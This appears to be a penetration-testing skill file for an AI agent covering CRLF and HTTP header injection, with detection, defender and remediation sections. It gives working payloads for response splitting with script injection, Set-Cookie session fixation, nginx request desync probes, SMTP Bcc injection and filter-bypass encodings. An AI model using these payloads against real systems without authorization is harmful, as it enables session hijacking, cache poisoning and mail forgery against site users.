---
name: godmode-crlf-injection
description: "CRLF and header injection for authorized web testing: response header injection and HTTP response splitting through redirect targets, cookies, filenames and reflected headers; Set-Cookie session fixation, Clear-Site-Data, CSP and reporting-header (Reporting-Endpoints, NEL) injection, Link-header CSS, No-Vary-Search cache persistence and Content-Encoding escaping bypasses from Heyes 2026; bare-LF and Unicode-folding filter bypasses; request-header injection to upstreams via nginx $uri (CRLF-powered desync, hand-off to godmode-request-smuggling); SMTP command and email header injection (Netty CVE-2025-59419); cpp-httplib null-byte CRLF (CVE-2025-0825); log injection. Tools: Burp Suite, CRLFuzz, Nuclei. Load when user input may land in a response or upstream header or a mail command. Do not use for pure HTTP desync without header injection (godmode-request-smuggling)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / HTTP headers / mail-sending features"
severity: medium
difficulty: intermediate
triggers:
  - "crlf injection"
  - "header injection"
  - "response splitting"
  - "http response splitting"
  - "%0d%0a"
  - "set-cookie injection"
  - "smtp header injection"
  - "crlfuzz"
tags:
  - injection
  - crlf
  - http-headers
  - response-splitting
  - web
mitre:
  - T1190
cwe:
  - CWE-113
  - CWE-93
  - CWE-117
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-15"
  - "WSTG-INPV-10"
capec:
  - CAPEC-34
  - CAPEC-105
  - CAPEC-134
tools:
  - burp-suite
  - crlfuzz
  - nuclei
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-request-smuggling
  - godmode-open-redirect
  - godmode-session-attacks
  - godmode-web-cache-poisoning
  - godmode-xss
  - godmode-niche-injection
authorization: required
sources:
  - title: "PortSwigger Research (Gareth Heyes) — What damage can you do with response header injection?"
    url: "https://portswigger.net/research/response-header-injection"
    date: "2026-12-17"
    kind: research
  - title: "PortSwigger Research (Tom Stacey, Tobia Righi) — CRLF-Powered Desync Attacks: Beheading HTTP Streams"
    url: "https://portswigger.net/research/crlf-powered-desync-attacks"
    date: "2026-08-05"
    kind: research
  - title: "PortSwigger Research (Gareth Heyes) — Splitting the email atom"
    url: "https://portswigger.net/research/splitting-the-email-atom"
    date: "2024-08-07"
    kind: research
  - title: "CVE-2025-0825 — cpp-httplib CRLF filter bypass with null-byte prefix"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-0825"
    date: "2025-02-04"
    kind: cve
  - title: "CVE-2025-59419 — Netty netty-codec-smtp SMTP command injection"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-59419"
    date: "2025-10-15"
    kind: cve
  - title: "hackvertor/response-header-injection — tools from the 2026 research"
    url: "https://github.com/hackvertor/response-header-injection"
    date: "2026-12"
    kind: tool
  - title: "t0xodile/crlf-powered-desync-scanner (Burp extension)"
    url: "https://github.com/t0xodile/crlf-powered-desync-scanner"
    date: "2026-08"
    kind: tool
  - title: "turtlesec-software/crlf-desyncs (Nuclei templates)"
    url: "https://github.com/turtlesec-software/crlf-desyncs"
    date: "2026-08"
    kind: tool
  - title: "PayloadsAllTheThings — CRLF Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CRLF%20Injection"
    kind: research
  - title: "Bugcrowd Vulnerability Rating Taxonomy (release 2026-07-08)"
    url: "https://github.com/bugcrowd/vulnerability-rating-taxonomy"
    date: "2026-07-08"
    kind: standard
  - title: "CRLFuzz"
    url: "https://github.com/dwisiswant0/crlfuzz"
    kind: tool
  - title: "Nuclei templates — generic CRLF injection"
    url: "https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/crlf-injection-generic.yaml"
    kind: tool
---

# CRLF & Header Injection

When user input reaches an HTTP header without line-break neutralization, the attacker adds headers or, on HTTP/1.1, ends the header block and writes the body. It is often triaged as low severity. Gareth Heyes' December 2026 research shows a single injected header can fix sessions, persist reflected XSS in the browser cache, log every URL a victim visits, leak inline secrets through reporting endpoints, and beat HTML escaping through `Content-Encoding`. On the request side, the same bug in a reverse proxy splits upstream requests and leads to desync.

> **Authorization:** Only test within a written, authorized scope. Injected headers can be cached by CDNs and browsers (and NEL policies persist for the policy lifetime): use unique, harmless markers, a cache-buster, short `max_age` values, your own browser profile, and collectors you control. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find reflection into headers**: redirect params (`Location`), language/theme params (`Set-Cookie`), download names (`Content-Disposition`), CORS origin echo, custom `X-*` echoes, path segments in redirects.
2. **Probe** `%0d%0a`, then bare `%0a`, then encoded and Unicode variants, with a marker header.
3. **Classify**: response header injection, full response splitting (body control), or request-header injection to an upstream.
4. **Escalate** by impact: Set-Cookie fixation, Clear-Site-Data, reporting/NEL, CSP, cache persistence, XSS via split or `Content-Encoding`, desync.
5. **Mail features**: test contact/invite/reset forms for SMTP header and command injection.
6. **Prove** with a marker and a non-persistent impact; report with neutralization fix.

---

## Reconnaissance & Surface Mapping

```text
GET /redirect?url=/home                   -> Location: /home
GET /set-lang?lang=en                     -> Set-Cookie: lang=en
GET /download?name=report.pdf             -> Content-Disposition: attachment; filename="report.pdf"
GET /some/path                            -> nginx: return 302 https://example.com$uri;
GET /api?callback=x                       -> custom header echo
POST /contact  name=..&email=..&subject=..  -> mail header / SMTP command
```

Also list reverse-proxy configurations you can see (open source, leaked configs, error pages): `proxy_pass http://backend$uri;`, `return 302 https://host$uri;`, `$document_uri`, and regex captures that do not exclude whitespace are the request-side root causes (PortSwigger, 2026-08-05). OpenResty and Tengine inherit nginx behavior.

---

## Detection & Triage

```text
/redirect?url=%0d%0aX-Crlf-Test:%20marker123
/redirect?url=%0aX-Crlf-Test:%20marker123          # bare LF
/redirect?url=%0dX-Crlf-Test:%20marker123          # bare CR
/redirect?url=%00%0d%0aX-Crlf-Test:%20marker123    # null-byte prefix (cpp-httplib CVE-2025-0825)
/%0d%0aX-Crlf-Test:%20marker123                     # path-based (proxies, redirects)
```

Decision tree:

- `X-Crlf-Test: marker123` appears as its own header → response header injection confirmed.
- Your marker appears inside the original header value with `%0d%0a` decoded to spaces or stripped → neutralized; try variants in [bypasses](bypasses.md).
- Injection lands in a request the server sends upstream (marker visible in reflected request echo, or upstream returns 400/505/501/417 to injected garbage) → request-header injection: go to the desync section.
- Over HTTP/2 or HTTP/3, newlines in header values are rejected by the protocol layer; retest over HTTP/1.1 (Heyes notes the bare-LF split is HTTP/1.1 only).

Automate a first sweep, then confirm by hand:

```bash
crlfuzz -l urls.txt -s -c 20 | tee crlf_hits.txt
nuclei -l urls.txt -tags crlf -o nuclei_crlf.txt
```

---

## Exploitation

### Response splitting (HTTP/1.1, body control)

```text
%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>     # Firefox splits on bare LF
```

Heyes reports Firefox splits header lines on a bare LF and ends headers on an empty line, so filters that strip only CRLF pairs fail.

### Session fixation via Set-Cookie and Clear-Site-Data

```text
%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax
%0d%0aClear-Site-Data:%20%22cookies%22,%20%22storage%22%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax
```

Clear-Site-Data wipes the victim's existing cookies so the planted pre-login session wins (Safari honours it only over HTTPS with quoted values; Heyes recommends two responses for reliable ordering). Impact depends on the app keeping the session id across login; otherwise it enables login CSRF. See `godmode-session-attacks`.

### Header-only impacts (no body control needed)

| Injected header | Effect | Browser (per Heyes 2026) |
|---|---|---|
| `Link: <data:text/css,...>; rel="StyleSheet"` | CSS injection / defacement from a header | Firefox |
| `No-Vary-Search: params` + `Cache-Control: max-age=...` | cached response served for any query string on the path; reflected XSS persists across restarts (cross-site navigation cache key caveat) | Chrome |
| `Reporting-Endpoints` + `Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep` | first 40 chars of inline scripts/handlers (CSRF tokens) sent to attacker | Chrome, Firefox, Safari |
| `require-trusted-types-for 'script'` with `report-sample` | strings passed to DOM sinks reported, no XSS needed | Chrome, Firefox, Safari |
| `Connection-Allowlist-Report-Only: ();report-to=ep` | reports every connection URL the page makes | Chrome |
| `Report-To` + `NEL` with `success_fraction:1.0` | persistent per-origin request logger; full URLs incl. reset/access tokens | Chrome (HTTPS, no proxy) |
| `Content-Security-Policy` (enforcing) | weaken or replace the page's policy, or break the page | all |
| `Content-Encoding: br`/`gzip`/`deflate` | escaped input decoded as markup after decompression | Chrome, Safari, Firefox |

Full header strings are in [arsenal](arsenal.md). Reporting endpoints must be HTTPS and answer CORS preflight. NEL policies persist until cleared by the site's own NEL header, `max_age=0`, Clear-Site-Data or browsing-data deletion, so for PoCs use a small `max_age` and clear it afterwards.

### Content-Encoding escaping bypass

If the attacker can add `Content-Encoding` and control bytes at the start of the body, HTML escaping applied to compressed bytes no longer protects: Huffman-coded streams need not contain `<`, `>`, `"`, `'` or `&`. Heyes built a 43-byte brotli stream for `<script>alert(1)</script>` and a deflate search that treats the server's own JSON prefix as part of the stream; tools are in `hackvertor/response-header-injection`. Duplicate `Content-Type` headers are joined by Chrome, which uses the last parseable value (`Content-Type: text/html;x="` when your header comes first). Not universal: a pretty-printed JSON prefix with a newline was not exploitable.

### Cache poisoning via header injection

An injected `Set-Cookie`, `Location` or `Content-Type` on a cacheable URL is served to everyone who hits that cache key. Confirm the response is cached (`Age`, `X-Cache: HIT`) on a unique cache-buster first; coordinate with `godmode-web-cache-poisoning`.

### Request-header injection and CRLF-powered desync

nginx `proxy_pass http://backend$uri;` URL-decodes `%0d%0a` in the path into real line breaks in the upstream request (Stacey and Righi, 2026-08-05). Probe shapes that aim for a predictable upstream status code (the research used an invalid HTTP version for 505, `Transfer-Encoding: x` for 501 and `Expect` for 417):

```text
GET /x%20HTTP/13.37%0d%0aX:%20y HTTP/1.1            # upstream 505 (invalid version)
GET /x%0d%0aTransfer-Encoding:%20x%0d%0aX:%20y      # upstream 501
GET /x%0d%0aExpect:%20y%0d%0aX:%20y                 # upstream 417
```

Two CRLFs split the request (response queue poisoning); an injected `Transfer-Encoding` alongside the proxy's `Content-Length` gives CL.TE. These affect other users' connections: stop at the status-code proof and switch to `godmode-request-smuggling` for any further work, under explicit approval. Tooling: the `crlf-powered-desync-scanner` Burp extension and TurtleSec's `crlf-desyncs` Nuclei templates.

### SMTP command and email header injection

Contact, invite, share and password-reset features often build mail headers or SMTP commands from input.

```text
email=tester@yourdomain.example%0d%0aBcc:%20tester2@yourdomain.example
subject=Hi%0d%0aBcc:%20tester2@yourdomain.example
name=Test%0d%0aContent-Type:%20text/html
```

Netty's SMTP codec before 4.1.128.Final and 4.2.7.Final concatenated parameters into commands without CR/LF checks, so `SmtpRequests.rcpt(recipient)` with CRLF in the recipient could inject further SMTP commands and forge mail (CVE-2025-59419). Address-parser discrepancies that beat domain-based trust without CRLF (encoded-word, source routes, Unicode overflow, Punycode) are covered by Heyes' "Splitting the email atom" (2024-08-07); test them in sign-up and SSO flows with `godmode-auth-bypass`.

### Log injection

`%0d%0a` (and ANSI escape sequences) in fields written to plain-text logs forge entries or hide activity (CWE-117). Report only when log integrity matters to the program; it is usually low severity.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-12 | Header-only impacts: bare-LF split, Link CSS, Clear-Site-Data fixation, No-Vary-Search persistence, reporting/NEL exfiltration, Content-Encoding escaping bypass | Chrome, Firefox, Safari (varies per technique) | Heyes 2026-12-17 |
| 2026-08 | CRLF-powered desync: nginx `$uri`/`$document_uri` in `proxy_pass`/`return` → request splitting, response queue poisoning, CL.TE, desync worms | nginx, OpenResty, Tengine | Stacey and Righi 2026-08-05 |
| 2025-10 | CVE-2025-59419 SMTP command injection via CRLF in recipient | Netty < 4.1.128.Final / < 4.2.7.Final | CVE record (CWE-93) |
| 2025-02 | CVE-2025-0825 null-byte-prefixed CRLF bypasses filter | cpp-httplib v0.17.3 to v0.18.3 | CVE record (CWE-113) |
| 2024-08 | Email address parser discrepancies | mail libraries, sign-up and SSO domain checks | Heyes 2024-08-07 |

---

## WAF / Filter / Defense Bypass

- Bare `%0a` or bare `%0d` when only the `\r\n` pair is filtered; `%00` prefix where a filter stops at null (CVE-2025-0825 class).
- Double encoding `%250d%250a` when one layer decodes before the vulnerable one.
- Unicode characters whose low byte is CR/LF (`%E5%98%8A` U+560A → `\n`, `%E5%98%8D` U+560D → `\r`) where a server truncates code points to bytes; reported against Twitter in 2015 and listed in PayloadsAllTheThings.
- Path-based injection when query parameters are sanitized but the path is reflected into `Location`.

Full ladder: [bypasses](bypasses.md). Cross-surface encoding: `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- **Baseline proof:** response showing your injected `X-Crlf-Test: <unique>` header.
- **Fixation:** set a cookie named `crlf_poc` (not the real session name) in your own browser, show it in DevTools, then show the same with the session cookie only on your own test account.
- **Reporting/NEL:** point at your own HTTPS collector with `max_age` of 60-300 seconds, visit with your own browser, show the collected report, then send `max_age=0` to clear.
- **XSS via split:** `alert(document.domain)` in your browser, with a cache-buster so no cache stores it.
- **Desync:** status-code probe only (505/501/417); escalate solely under explicit approval via `godmode-request-smuggling`.
- **SMTP:** inject a `Bcc` to a second mailbox you own; never send mail to third parties.

---

## Detection / Defender View

- **Access logs / WAF:** `%0d`, `%0a`, `%00%0d%0a`, `%E5%98%8A`, `%250d` in query strings and paths, especially on redirect, language and download endpoints; header names (`Set-Cookie:`, `Content-Type:`, `NEL:`, `Report-To:`) appearing inside parameter values. OWASP CRS has response-splitting rules in its 921 (protocol attack) group.
- **Response monitoring:** unexpected `Set-Cookie`, `Clear-Site-Data`, `NEL`, `Report-To`, `Reporting-Endpoints`, `No-Vary-Search` or duplicate `Content-Type`/`Content-Encoding` headers at the edge; CDN logs showing cached responses with headers the origin never sets.
- **Upstream signals:** sudden 400/417/501/505 rates from backends behind nginx (desync probing), and backends logging requests with unexpected headers.
- **Mail:** outbound messages from web forms with extra `Bcc`/`Cc` recipients or multiple `RCPT TO` per form submission.
- **Browser side:** report collectors receiving reports for origins you did not configure (defenders running their own NEL can spot foreign policies).

## Remediation

- **Reject or encode CR, LF and NUL** (and any control character) in every value that goes into a header, cookie, redirect URL, filename or mail header; prefer rejecting the request over stripping.
- **Use framework APIs** that validate header values (modern Node, Python, Java and Go HTTP stacks reject newlines; upgrade cpp-httplib past v0.18.3 and Netty to 4.1.128.Final / 4.2.7.Final or later).
- **Encode redirect targets** with a URL encoder and allow-list destinations (`godmode-open-redirect`).
- **Fix proxy configs**: do not use `$uri`/`$document_uri` in `proxy_pass` or `return`; use `$request_uri` or no URI part, and exclude whitespace from regex captures.
- **Mail**: use a library that builds headers from structured fields and validates addresses; never concatenate user input into SMTP commands or raw headers; disable RFC 2047 encoded-word parsing in addresses where supported.
- **Defense in depth**: emit your own `NEL`/`Reporting-Endpoints` if you use them (overrides injected policies), set `Cache-Control: private/no-store` on personalized responses, and serve over HTTP/2 or HTTP/3 end to end where possible.
- **Logs**: encode CR/LF in logged values or use structured (JSON) logging.

## Engagement Cheatsheet

```bash
# 1. sweep
crlfuzz -l urls.txt -s -c 20 | tee crlf.txt
nuclei -l urls.txt -tags crlf -o nuclei_crlf.txt
# 2. confirm by hand (HTTP/1.1)
curl -sk --http1.1 -D - -o /dev/null "https://t/redirect?url=%0d%0aX-Crlf-Test:%20m$RANDOM"
curl -sk --http1.1 -D - -o /dev/null "https://t/redirect?url=%0aX-Crlf-Test:%20m$RANDOM"
# 3. path-based / proxy
curl -sk --http1.1 -D - -o /dev/null "https://t/%0d%0aX-Crlf-Test:%20m1"
# 4. upstream status-code probe (stop here; then godmode-request-smuggling)
curl -sk --http1.1 -o /dev/null -w '%{http_code}\n' "https://t/x%20HTTP/13.37%0d%0aX:%20y"
```

## Pitfalls & OPSEC

- curl and browsers normalize some sequences; send raw bytes with Burp Repeater (HTTP/1.1, "Update Content-Length" off where relevant) to see what the server really receives.
- A header that appears only in a proxy's debug echo, not in the browser's response, is not browser-exploitable.
- HTTP/2 and HTTP/3 front ends reject newlines; the bug may still exist on the HTTP/1.1 origin path or in request-side injection.
- Injected `Cache-Control`/`No-Vary-Search`/NEL can persist beyond your test; use short lifetimes and clean up.
- Bugcrowd's VRT (2026-07-08) rates Response Splitting (CRLF) as P3 on its own; show a concrete impact from the table above before claiming more.

## Key References

- CWE-113, CWE-93, CWE-117; CAPEC-34, CAPEC-105, CAPEC-134; OWASP A03:2021 / A05:2025; WSTG-INPV-15 (HTTP Splitting/Smuggling), WSTG-INPV-10 (IMAP/SMTP Injection); ATT&CK T1190.
- Heyes — What damage can you do with response header injection? (2026-12-17) — https://portswigger.net/research/response-header-injection
- Stacey and Righi — CRLF-Powered Desync Attacks (2026-08-05) — https://portswigger.net/research/crlf-powered-desync-attacks
- Heyes — Splitting the email atom (2024-08-07) — https://portswigger.net/research/splitting-the-email-atom
- NVD — CVE-2025-0825 https://nvd.nist.gov/vuln/detail/CVE-2025-0825 ; CVE-2025-59419 https://nvd.nist.gov/vuln/detail/CVE-2025-59419
- Tools — https://github.com/hackvertor/response-header-injection · https://github.com/t0xodile/crlf-powered-desync-scanner · https://github.com/turtlesec-software/crlf-desyncs · https://github.com/dwisiswant0/crlfuzz · https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/crlf-injection-generic.yaml
- PayloadsAllTheThings — CRLF Injection — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CRLF%20Injection
- Bugcrowd VRT — https://github.com/bugcrowd/vulnerability-rating-taxonomy
